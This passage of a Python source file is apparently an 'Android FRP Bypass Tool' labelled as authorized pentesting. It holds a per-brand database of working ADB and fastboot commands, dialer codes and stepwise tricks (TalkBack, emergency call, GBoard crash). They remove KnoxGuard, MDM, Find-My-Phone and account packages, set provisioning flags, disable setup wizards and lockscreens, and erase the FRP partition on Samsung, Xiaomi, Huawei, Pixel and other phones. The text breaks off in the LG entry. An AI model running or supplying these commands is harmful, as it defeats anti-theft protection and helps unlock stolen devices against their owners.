#!/usr/bin/env python3
"""
Android FRP Bypass Tool v4.0 — Multi-Brand Factory Reset Protection Pentesting
Authorized Use Only — For security assessment of Android devices

Supported Brands:
  - Samsung    (KnoxGuard, MDM, Dialer Codes)
  - Xiaomi     (Mi Account, Find Device, EDL Mode)
  - Huawei     (Huawei ID, Test Point, EDL)
  - Vivo       (Vivo Account, ADB Format Tool)
  - OPPO       (ColorOS, *#899# Dialer)
  - OnePlus    (OxygenOS, Dialer Codes)
  - Realme     (Realme UI, *#899# Dialer)
  - Google Pixel (Fastboot FRP Erase, Bootloader Unlock)
  - LG         (LG Account, Fastboot Erase)
  - Motorola   (Moto GBoard Exploit, Fastboot)
  - Sony       (Xperia, Fastboot)
  - Tecno/Infinix/Itel (MTK, EDL Mode)
  - Nokia/HMD  (Fastboot, OST LA Tool)
  - Asus       (ZenUI, Fastboot)
  - Generic    (ADB Commands, Fastboot, TalkBack, OTG)

Requirements:
  pip install -r requirements.txt
  adb and fastboot (Android Platform Tools):
    winget install --id Google.PlatformTools -e
  On Windows, use run.bat (CLI) or run_web.bat (Web UI).
  Web UI: python frp_bypass.py --web  then open http://127.0.0.1:8765
"""

import subprocess
import sys
import os
import time
import re
import json
import shutil
import socket
import threading
import hashlib
from pathlib import Path
from typing import List, Optional, Tuple, Dict, Any, Callable
from dataclasses import dataclass, field, asdict
from enum import Enum
from datetime import datetime
from abc import ABC, abstractmethod

# ─── Rich UI ────────────────────────────────────────────────────────────────

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    from rich.syntax import Syntax
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn
    from rich import print as rprint
    from rich.markdown import Markdown
    from rich.columns import Columns
    from rich.layout import Layout
    from rich.live import Live
    from rich.text import Text
    from rich.prompt import Prompt, Confirm
    RICH_AVAILABLE = True
    console = Console()
except ImportError:
    RICH_AVAILABLE = False
    # Fallback print
    def rprint(*args, **kwargs):
        print(*args)

# ─── Constants ──────────────────────────────────────────────────────────────

BANNER = """
╔══════════════════════════════════════════════════════════════════╗
║         Android FRP Bypass Tool v4.0 — Multi-Brand              ║
║     Factory Reset Protection — Penetration Testing Suite        ║
║         Authorized Security Assessment Only                     ║
╚══════════════════════════════════════════════════════════════════╝
"""

OUTPUT_DIR = Path("frp_bypass_output")
OUTPUT_DIR.mkdir(exist_ok=True)
UPLOAD_DIR = OUTPUT_DIR / "uploads"
UPLOAD_DIR.mkdir(exist_ok=True)

REQUIRED_TOOLS = ["adb", "fastboot"]

GOOGLE_REMOVAL_COMMANDS: List[Dict[str, str]] = [
    {"cmd": "pm clear com.google.android.gsf", "desc": "Clear Google Services Framework"},
    {"cmd": "pm clear com.google.android.gms", "desc": "Clear Google Play Services"},
    {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
    {"cmd": "settings put global device_provisioned 1", "desc": "Set device provisioned"},
    {"cmd": "settings put secure user_setup_complete 1", "desc": "Setup complete (secure store)"},
    {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable Google setup wizard"},
    {"cmd": "pm disable-user --user 0 com.google.android.gsf.login 2>/dev/null", "desc": "Disable GSF login"},
]

CHIPSET_RULES: List[Tuple[List[str], str, bool, bool]] = [
    (["mt6", "mt8", "mt68", "mediatek", "mtk", "mt67", "mt69"], "MediaTek", True, False),
    (["msm", "sdm", "sm8", "sm7", "sm6", "qualcomm", "snapdragon", "lahaina", "taro", "kalama"], "Qualcomm", False, True),
    (["exynos", "universal", "s5e", "slsi", "erd"], "Samsung Exynos", False, False),
    (["kirin", "hi3", "hi6", "kirin9", "kirin8"], "Huawei Kirin", False, False),
    (["unisoc", "sprd", "sc98", "ums5"], "Unisoc", True, False),
    (["tensor", "gs101", "gs201", "zuma"], "Google Tensor", False, True),
]

# ─── Brand Enum ─────────────────────────────────────────────────────────────

class Brand(Enum):
    SAMSUNG = "samsung"
    XIAOMI = "xiaomi"
    HUAWEI = "huawei"
    VIVO = "vivo"
    OPPO = "oppo"
    ONEPLUS = "oneplus"
    REALME = "realme"
    GOOGLE = "google"
    LG = "lg"
    MOTOROLA = "motorola"
    SONY = "sony"
    TECNO = "tecno"
    INFINIX = "infinix"
    ITEL = "itel"
    NOKIA = "nokia"
    ASUS = "asus"
    HTC = "htc"
    LENOVO = "lenovo"
    GENERIC = "generic"

    @classmethod
    def from_string(cls, s: str) -> "Brand":
        s = s.lower().strip()
        mapping = {
            "samsung": cls.SAMSUNG, "xiaomi": cls.XIAOMI, "redmi": cls.XIAOMI,
            "poco": cls.XIAOMI, "huawei": cls.HUAWEI, "honor": cls.HUAWEI,
            "vivo": cls.VIVO, "oppo": cls.OPPO, "oneplus": cls.ONEPLUS,
            "realme": cls.REALME, "google": cls.GOOGLE, "pixel": cls.GOOGLE,
            "lg": cls.LG, "motorola": cls.MOTOROLA, "moto": cls.MOTOROLA,
            "sony": cls.SONY, "xperia": cls.SONY, "tecno": cls.TECNO,
            "infinix": cls.INFINIX, "itel": cls.ITEL, "nokia": cls.NOKIA,
            "asus": cls.ASUS, "htc": cls.HTC, "lenovo": cls.LENOVO,
        }
        return mapping.get(s, cls.GENERIC)


# ─── Brand Configuration ────────────────────────────────────────────────────

@dataclass
class ExploitMethod:
    """A specific FRP bypass method/technique."""
    name: str
    description: str
    difficulty: str  # easy / medium / hard
    requires_usb_debugging: bool = False
    requires_bootloader_unlock: bool = False
    requires_edl: bool = False
    requires_test_point: bool = False
    requires_physical_access: bool = False
    adb_steps: List[str] = field(default_factory=list)
    fastboot_steps: List[str] = field(default_factory=list)
    manual_steps: List[str] = field(default_factory=list)
    success_rate: str = ""


@dataclass
class BrandConfig:
    """Brand-specific FRP bypass configuration."""
    name: str
    brand_id: Brand
    aliases: List[str] = field(default_factory=list)
    package_patterns: List[str] = field(default_factory=list)
    dialer_codes: List[str] = field(default_factory=list)
    fastboot_commands: List[str] = field(default_factory=list)
    adb_commands: List[Dict[str, str]] = field(default_factory=list)
    test_point: bool = False
    edl_required: bool = False
    mtk_required: bool = False
    bootloader_unlock: bool = False
    brand_account: str = ""
    methods: List[ExploitMethod] = field(default_factory=list)
    notes: List[str] = field(default_factory=list)

    def to_dict(self) -> Dict:
        return {
            "brand": self.name,
            "aliases": self.aliases,
            "dialer_codes": self.dialer_codes,
            "adb_commands": len(self.adb_commands),
            "fastboot_commands": self.fastboot_commands,
            "test_point": self.test_point,
            "edl_mode": self.edl_required,
            "bootloader_unlock": self.bootloader_unlock,
            "methods": [m.name for m in self.methods],
        }


# ─── Full Brand Database ───────────────────────────────────────────────────

def build_brand_database() -> Dict[Brand, BrandConfig]:
    """Construct the complete multi-brand FRP bypass database."""
    db = {}

    db[Brand.SAMSUNG] = BrandConfig(
        name="Samsung",
        brand_id=Brand.SAMSUNG,
        aliases=["samsung", "galaxy", "knox"],
        package_patterns=["com.samsung.*", "com.sec.*", "com.google.android.*"],
        dialer_codes=["*#0*#", "*#011#", "*#0228#", "*#9900#", "*#9090#"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "am start -n com.google.android.gsf.login.LoginActivity", "desc": "Launch LoginActivity"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set provisioned flag"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm disable-user --user 0 com.sec.android.app.SecSetupWizard 2>/dev/null", "desc": "Disable Samsung setup wizard"},
            {"cmd": "pm uninstall --user 0 com.samsung.android.kgclient 2>/dev/null", "desc": "Remove KnoxGuard"},
            {"cmd": "pm uninstall --user 0 com.samsung.android.mdm 2>/dev/null", "desc": "Remove MDM"},
            {"cmd": "pm disable-user --user 0 com.sec.enterprise.knox.cloudmdm.smdms 2>/dev/null", "desc": "Disable Knox MDM"},
            {"cmd": "pm uninstall --user 0 com.samsung.android.app.omcagent 2>/dev/null", "desc": "Remove OMC agent"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm uninstall --user 0 com.samsung.android.kgclient 2>/dev/null; pm uninstall --user 0 com.samsung.android.kgclient2 2>/dev/null; pm uninstall --user 0 com.samsung.android.knoxsetupwizardclient 2>/dev/null", "desc": "Remove all Knox packages"},
            {"cmd": "pm list packages | grep -E 'knox|mdm|kgc|samsung.android.knox'", "desc": "List Knox packages"},
            {"cmd": "settings put global lock_screen_lock_after_timeout 0", "desc": "Disable lock screen timeout"},
            {"cmd": "settings put secure lockscreen.disabled 1", "desc": "Disable lockscreen"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        test_point=False,
        methods=[
            ExploitMethod("ADB + Dialer Codes", "Use Samsung dialer codes to access hidden menu, enable USB debugging, then execute ADB commands", "easy", requires_usb_debugging=True, success_rate="High (up to Android 13)"),
            ExploitMethod("SamFW Tool / Combination Firmware", "Flash combination firmware via Odin then remove FRP using SamFW tool", "medium", success_rate="Very High"),
            ExploitMethod("EDL Mode + Test Point", "For Exynos/Qualcomm Samsung devices — use test point to enter EDL, bypass via EDL tool", "hard", requires_edl=True, requires_test_point=True, success_rate="High (Qualcomm/Exynos)"),
            ExploitMethod("TalkBack Exploit", "Use TalkBack accessibility to navigate to settings and bypass FRP", "easy", success_rate="Medium (Android 10+)"),
            ExploitMethod("OTG + Mouse Exploit", "Use OTG cable with mouse to navigate setup wizard bypasses", "easy", success_rate="Medium"),
        ],
        notes=[
            "Samsung secret codes work on most devices up to Android 13",
            "KnoxGuard removal requires ADB authorization",
            "SamFW tool can bypass without ADB via combination firmware",
            "For Android 14+: use EDL mode with test point on Exynos/Qualcomm",
            "Check FRP lock status: adb shell getprop ro.boot.frpLock"
        ]
    )

    db[Brand.XIAOMI] = BrandConfig(
        name="Xiaomi / Redmi / POCO",
        brand_id=Brand.XIAOMI,
        aliases=["xiaomi", "redmi", "poco", "miui"],
        package_patterns=["com.xiaomi.*", "com.miui.*"],
        dialer_codes=["*#*#64663#*#*", "*#*#6484#*#*", "*#*#717#*#*"],
        adb_commands=[
            {"cmd": "pm uninstall -k --user 0 com.xiaomi.finddevice", "desc": "Remove Mi Find Device"},
            {"cmd": "pm uninstall -k --user 0 com.xiaomi.account", "desc": "Remove Mi Account"},
            {"cmd": "pm clear com.xiaomi.finddevice", "desc": "Clear Find Device data"},
            {"cmd": "pm clear com.xiaomi.account", "desc": "Clear Mi Account data"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable Google setup wizard"},
            {"cmd": "pm disable-user --user 0 com.miui.setupwizard 2>/dev/null", "desc": "Disable MIUI setup wizard"},
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login activity"},
            {"cmd": "settings put secure user_setup_complete 1", "desc": "Alternate setup flag"},
            {"cmd": "pm uninstall -k --user 0 com.miui.cloudservice 2>/dev/null", "desc": "Remove Mi Cloud service"},
            {"cmd": "pm uninstall -k --user 0 com.xiaomi.micloud.sdk 2>/dev/null", "desc": "Remove Mi Cloud SDK"},
            {"cmd": "settings put global miui_find_device_enable 0 2>/dev/null", "desc": "Disable find device"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot erase config",
            "fastboot erase persist",
            "fastboot reboot",
        ],
        edl_required=True,
        bootloader_unlock=True,
        brand_account="Xiaomi / Mi Account",
        methods=[
            ExploitMethod("ADB + Package Remove", "With USB debugging, remove Mi Account and Find Device packages", "easy", requires_usb_debugging=True, success_rate="High (MIUI 12-14)"),
            ExploitMethod("Fastboot FRP Erase", "If bootloader unlocked, use fastboot erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("EDL Mode (Qualcomm)", "Enter EDL mode via test point or fastboot, bypass using QFIL/QPST", "hard", requires_edl=True, success_rate="High"),
            ExploitMethod("MTK Client (MediaTek)", "Use mtkclient to bypass FRP on MTK Xiaomi devices", "medium", requires_edl=True, success_rate="High (MTK devices)"),
            ExploitMethod("TalkBack + Settings", "TalkBack accessibility bypass via emergency call on FRP screen", "easy", success_rate="Medium"),
        ],
        notes=[
            "EDL mode required for some Xiaomi devices (auth needed)",
            "Mi Account bypass requires removing com.xiaomi.finddevice",
            "Fastboot erase frp works on unlocked bootloaders",
            "For MIUI 14+: use TalkBack exploit or EDL mode",
            "MTK devices: use mtkclient for bypass",
            "Xiaomi tool: MiFlashTool for EDL flashing"
        ]
    )

    db[Brand.HUAWEI] = BrandConfig(
        name="Huawei / Honor",
        brand_id=Brand.HUAWEI,
        aliases=["huawei", "honor", "kirin"],
        package_patterns=["com.huawei.*", "com.honor.*"],
        dialer_codes=["*#*#2846579#*#*", "*#*#2846579159#*#*"],
        adb_commands=[
            {"cmd": "pm uninstall --user 0 com.huawei.hwid 2>/dev/null", "desc": "Remove Huawei ID"},
            {"cmd": "pm uninstall --user 0 com.huawei.hwstartupguide 2>/dev/null", "desc": "Remove startup guide"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm disable-user --user 0 com.huawei.android.hwsetupwizard 2>/dev/null", "desc": "Disable Huawei setup wizard"},
            {"cmd": "pm clear com.huawei.hwid", "desc": "Clear Huawei ID data"},
            {"cmd": "pm uninstall --user 0 com.huawei.cloudservice 2>/dev/null", "desc": "Remove Huawei Cloud"},
            {"cmd": "settings put secure user_setup_complete 1", "desc": "Alternate setup flag"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot erase userdata",
            "fastboot reboot",
        ],
        test_point=True,
        edl_required=True,
        bootloader_unlock=False,
        brand_account="Huawei ID",
        methods=[
            ExploitMethod("ADB + Package Remove", "With USB debugging, remove Huawei ID and startup guide", "easy", requires_usb_debugging=True, success_rate="Medium (older EMUI)"),
            ExploitMethod("Test Point + EDL", "Open device, short test point, enter EDL mode, use HiSuite/UnlockTool", "hard", requires_test_point=True, requires_edl=True, success_rate="Very High"),
            ExploitMethod("eRecovery + Reset", "Boot to eRecovery, factory reset from stock recovery", "easy", success_rate="Low (FRP persists on newer)"),
            ExploitMethod("DC Phoenix / UnlockTool", "Paid tool method using EDL mode with test point", "hard", requires_edl=True, success_rate="Very High"),
            ExploitMethod("Hisuite Proxy", "Use Hisuite Proxy to downgrade firmware and remove FRP", "medium", success_rate="High (older models)"),
        ],
        notes=[
            "Huawei test point method requires disassembling the device",
            "Find test point diagram for your specific model on forum.xda-developers.com",
            "EDL mode + UnlockTool is the most reliable method",
            "Huawei ID removal requires Hisuite or test point + EDL",
            "Kirin devices: use test point method for EDL mode",
            "Huawei bootloader unlock is no longer available officially"
        ]
    )

    db[Brand.VIVO] = BrandConfig(
        name="Vivo",
        brand_id=Brand.VIVO,
        aliases=["vivo", "funtouch"],
        package_patterns=["com.vivo.*", "com.bbk.*"],
        dialer_codes=["*#*#83781#*#*", "*#558#"],
        adb_commands=[
            {"cmd": "pm uninstall --user 0 com.vivo.assistant 2>/dev/null", "desc": "Remove Vivo Assistant"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable Google setup wizard"},
            {"cmd": "pm disable-user --user 0 com.vivo.setupwizard 2>/dev/null", "desc": "Disable Vivo setup wizard"},
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login activity"},
            {"cmd": "pm uninstall --user 0 com.bbk.account 2>/dev/null", "desc": "Remove BBK Account"},
            {"cmd": "pm clear com.vivo.findphone 2>/dev/null", "desc": "Clear Find Phone data"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot reboot",
        ],
        edl_required=True,
        mtk_required=True,
        brand_account="Vivo Account",
        methods=[
            ExploitMethod("Vivo ADB Format Tool", "Use specialized Vivo Format Tool for MTK devices in EDL mode", "medium", requires_edl=True, success_rate="High (MTK)"),
            ExploitMethod("Dialer + Engineering Menu", "Dial code on stock dialer, navigate to Settings, disable FRP", "easy", requires_usb_debugging=True, success_rate="Medium"),
            ExploitMethod("EDL Mode + SP Flash Tool", "For MediaTek Vivo devices, use SP Flash Tool with EDL", "hard", requires_edl=True, success_rate="High (MTK)"),
            ExploitMethod("TalkBack + Google Account", "Add Google account via TalkBack accessibility exploit", "medium", success_rate="Medium"),
        ],
        notes=[
            "Vivo ADB Format Tool works on MediaTek devices",
            "Recovery mode → Reboot with ADB → Use Vivo Format Tool",
            "Test point EDL mode for MTK devices",
            "Funtouch OS has specific dialer code exploits",
            "Most Vivo devices use MediaTek processors"
        ]
    )

    db[Brand.OPPO] = BrandConfig(
        name="OPPO",
        brand_id=Brand.OPPO,
        aliases=["oppo", "coloros"],
        package_patterns=["com.oppo.*", "com.coloros.*"],
        dialer_codes=["*#899#", "*#*#83781#*#*"],
        adb_commands=[
            {"cmd": "pm uninstall --user 0 com.oppo.oppofindmyphone 2>/dev/null", "desc": "Remove OPPO Find My Phone"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable Google setup wizard"},
            {"cmd": "pm disable-user --user 0 com.coloros.setupwizard 2>/dev/null", "desc": "Disable ColorOS setup wizard"},
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login activity"},
            {"cmd": "pm uninstall --user 0 com.oppo.account 2>/dev/null", "desc": "Remove OPPO Account"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        brand_account="OPPO Account",
        methods=[
            ExploitMethod("*#899# Engineering Menu", "Dial *#899#, navigate to engineering menu → settings → enable USB debugging", "easy", success_rate="High (ColorOS 11-13)"),
            ExploitMethod("ADB + Package Remove", "With USB debugging, remove OPPO Find My Phone and account packages", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("Fastboot Erase FRP", "With unlocked bootloader, fastboot erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("TalkBack Exploit", "Use TalkBack accessibility service to bypass FRP", "easy", success_rate="Medium"),
        ],
        notes=[
            "*#899# opens engineering menu on ColorOS",
            "From engineering menu, navigate to Settings",
            "Enable USB Debugging from Settings",
            "Then use ADB commands to bypass",
            "Some models require OEM unlock first"
        ]
    )

    db[Brand.ONEPLUS] = BrandConfig(
        name="OnePlus",
        brand_id=Brand.ONEPLUS,
        aliases=["oneplus", "oxygenos"],
        package_patterns=["com.oneplus.*", "com.oplus.*"],
        dialer_codes=["*#899#", "*#*#3646633#*#*"],
        adb_commands=[
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable Google setup wizard"},
            {"cmd": "pm disable-user --user 0 com.oplus.setupwizard 2>/dev/null", "desc": "Disable OPlus setup wizard"},
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login activity"},
            {"cmd": "am start -n com.google.android.gsf.login.LoginActivity", "desc": "Launch LoginActivity"},
            {"cmd": "pm disable --user 0 com.oneplus.setupwizard 2>/dev/null", "desc": "Disable OnePlus setup wizard"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot flashing unlock",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        brand_account="OnePlus Account",
        methods=[
            ExploitMethod("Fastboot FRP Erase", "Fastboot erase frp with unlocked bootloader — easiest method", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("*#899# Engineering Menu", "Dial code to access engineering menu → settings → enable debugging", "easy", success_rate="High (OxygenOS 11-13)"),
            ExploitMethod("ADB + Content Provider", "With USB debugging, use content provider to set provisioning flags", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("TalkBack Exploit", "Accessibility-based bypass on FRP screen", "easy", success_rate="Medium"),
            ExploitMethod("EDL Mode (Qualcomm)", "Enter EDL mode for deeper bypass", "hard", requires_edl=True, success_rate="Very High"),
        ],
        notes=[
            "OnePlus has bootloader unlock available officially",
            "Fastboot erase frp works on unlocked bootloaders",
            "Dialer code *#899# → engineering menu → settings access",
            "OxygenOS versions 12-14 have TalkBack exploit available",
            "OnePlus has MSM Download Tool for unbricking/EDL"
        ]
    )

    db[Brand.REALME] = BrandConfig(
        name="Realme",
        brand_id=Brand.REALME,
        aliases=["realme", "realmeui"],
        package_patterns=["com.realme.*", "com.oplus.*", "com.coloros.*"],
        dialer_codes=["*#899#", "*#*#83781#*#*"],
        adb_commands=[
            {"cmd": "pm uninstall --user 0 com.realme.findphone 2>/dev/null", "desc": "Remove Realme Find Phone"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable Google setup wizard"},
            {"cmd": "pm disable-user --user 0 com.realme.setupwizard 2>/dev/null", "desc": "Disable Realme setup wizard"},
            {"cmd": "pm disable-user --user 0 com.coloros.setupwizard 2>/dev/null", "desc": "Disable ColorOS setup wizard"},
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "pm uninstall --user 0 com.realme.account 2>/dev/null", "desc": "Remove Realme Account"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        brand_account="Realme Account",
        methods=[
            ExploitMethod("*#899# Engineering Menu", "Similar to OPPO — dial code, access engineering settings", "easy", success_rate="High (Realme UI 2.0-4.0)"),
            ExploitMethod("ADB + Package Remove", "Remove Realme Find Phone and account packages via ADB", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("Fastboot FRP Erase", "With unlocked bootloader, fastboot erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("TalkBack Exploit", "Accessibility exploit on Realme UI", "easy", success_rate="Medium"),
            ExploitMethod("EDL + MTK Client", "For MediaTek Realme devices", "hard", requires_edl=True, success_rate="High (MTK)"),
        ],
        notes=[
            "Similar to OPPO — uses ColorOS/Realme UI",
            "*#899# engineering menu exploit",
            "TalkBack exploit works on most Realme UI versions",
            "EDL mode available for MediaTek models",
            "Realme has bootloader unlock available officially"
        ]
    )

    db[Brand.GOOGLE] = BrandConfig(
        name="Google Pixel",
        brand_id=Brand.GOOGLE,
        aliases=["google", "pixel"],
        package_patterns=["com.google.android.*"],
        dialer_codes=["*#*#8255#*#*"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "am start -n com.google.android.gsf.login.LoginActivity", "desc": "Launch LoginActivity"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm disable --user 0 com.google.android.setupwizard.setupwizard 2>/dev/null", "desc": "Disable setup wizard activity"},
            {"cmd": "settings put secure user_setup_complete 1", "desc": "Set user setup complete"},
            {"cmd": "settings put secure away_complete 1", "desc": "Mark away complete"},
        ],
        fastboot_commands=[
            "fastboot flashing unlock",
            "fastboot erase frp",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        brand_account="Google Account",
        methods=[
            ExploitMethod("Fastboot FRP Erase", "Boot to bootloader, fastboot erase frp — fastest method", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("Emergency Call + Settings", "On FRP screen, tap emergency call → click map → share via settings", "easy", success_rate="High (Pixel 4-8)"),
            ExploitMethod("TalkBack + Add Account", "Accessibility service → Google Account add → bypass FRP", "easy", success_rate="Medium"),
            ExploitMethod("ADB + Provisioning Flags", "With USB debugging, set provisioning flags to skip FRP", "easy", requires_usb_debugging=True, success_rate="Very High"),
            ExploitMethod("Pixel Repair Mode", "Use Pixel repair mode fastboot commands to reset FRP", "medium", requires_bootloader_unlock=True, success_rate="High"),
        ],
        notes=[
            "Pixel easiest: fastboot erase frp (unlocked bootloader)",
            "If bootloader locked: use emergency call + TalkBack exploit",
            "Emergency call → click map image → share → settings access",
            "Pixel 6+ with Tensor: use the Settings exploit via emergency call",
            "After bypass: relock bootloader if needed",
            "Pixel 8+: Google added additional FRP protections, use repair mode"
        ]
    )

    db[Brand.MOTOROLA] = BrandConfig(
        name="Motorola",
        brand_id=Brand.MOTOROLA,
        aliases=["motorola", "moto"],
        package_patterns=["com.motorola.*", "com.motorola.ccc.*"],
        dialer_codes=["*#*#4636#*#*"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm disable-user --user 0 com.motorola.setupwizard 2>/dev/null", "desc": "Disable Moto setup wizard"},
            {"cmd": "pm disable --user 0 com.motorola.ccc.devmgr 2>/dev/null", "desc": "Disable Moto device manager"},
            {"cmd": "settings put secure user_setup_complete 1", "desc": "Set user setup complete"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot oem get_unlock_data",
            "fastboot reboot",
        ],
        bootloader_unlock=True,
        brand_account="Motorola / Google Account",
        methods=[
            ExploitMethod("GBoard Clipboard Crash", "On FRP screen, long-press keyboard → clipboard → rapidly tap suggestion → crash → settings", "easy", success_rate="High (Moto G/E series)"),
            ExploitMethod("Emergency Call Exploit", "Emergency call → contacts → navigate to settings", "easy", success_rate="Medium"),
            ExploitMethod("Fastboot FRP Erase", "With bootloader unlocked, fastboot erase frp", "easy", requires_bootloader_unlock=True, success_rate="Very High"),
            ExploitMethod("ADB + Content Provider", "With USB debugging, set provisioning flags", "easy", requires_usb_debugging=True, success_rate="High"),
            ExploitMethod("Bootloader Unlock + Erase", "Get unlock code from Motorola, unlock bootloader, then fastboot erase frp", "medium", requires_bootloader_unlock=True, success_rate="Very High"),
        ],
        notes=[
            "GBoard exploit: on FRP screen, open keyboard → clipboard",
            "Click a suggestion rapidly to crash GBoard → settings access",
            "Developer options → enable OEM unlock → fastboot erase frp",
            "Motorola bootloader unlock code available from motorola.com",
            "Some Moto devices have EDL mode for Qualcomm chipsets"
        ]
    )

    db[Brand.LG] = BrandConfig(
        name="LG",
        brand_id=Brand.LG,
        aliases=["lg"],
        package_patterns=["com.lge.*"],
        dialer_codes=["*#546368#*", "*#*#4636#*#*", "3845#*"],
        adb_commands=[
            {"cmd": "am start -n com.google.android.gsf.login/", "desc": "Launch GSF login"},
            {"cmd": "content insert --uri content://settings/secure --bind name:s:user_setup_complete --bind value:s:1", "desc": "Mark setup complete"},
            {"cmd": "settings put global device_provisioned 1", "desc": "Set device as provisioned"},
            {"cmd": "pm disable-user --user 0 com.google.android.setupwizard 2>/dev/null", "desc": "Disable setup wizard"},
            {"cmd": "pm clear com.google.android.gsf", "desc": "Clear GSF data"},
            {"cmd": "pm clear com.google.android.gms", "desc": "Clear Play Services data"},
            {"cmd": "pm disable-user --user 0 com.lge.setupwizard 2>/dev/null", "desc": "Disable LG setup wizard"},
            {"cmd": "pm uninstall --user 0 com.lge.account 2>/dev/null", "desc": "Remove LG Account"},
        ],
        fastboot_commands=[
            "fastboot erase frp",
            "fastboot reboot",
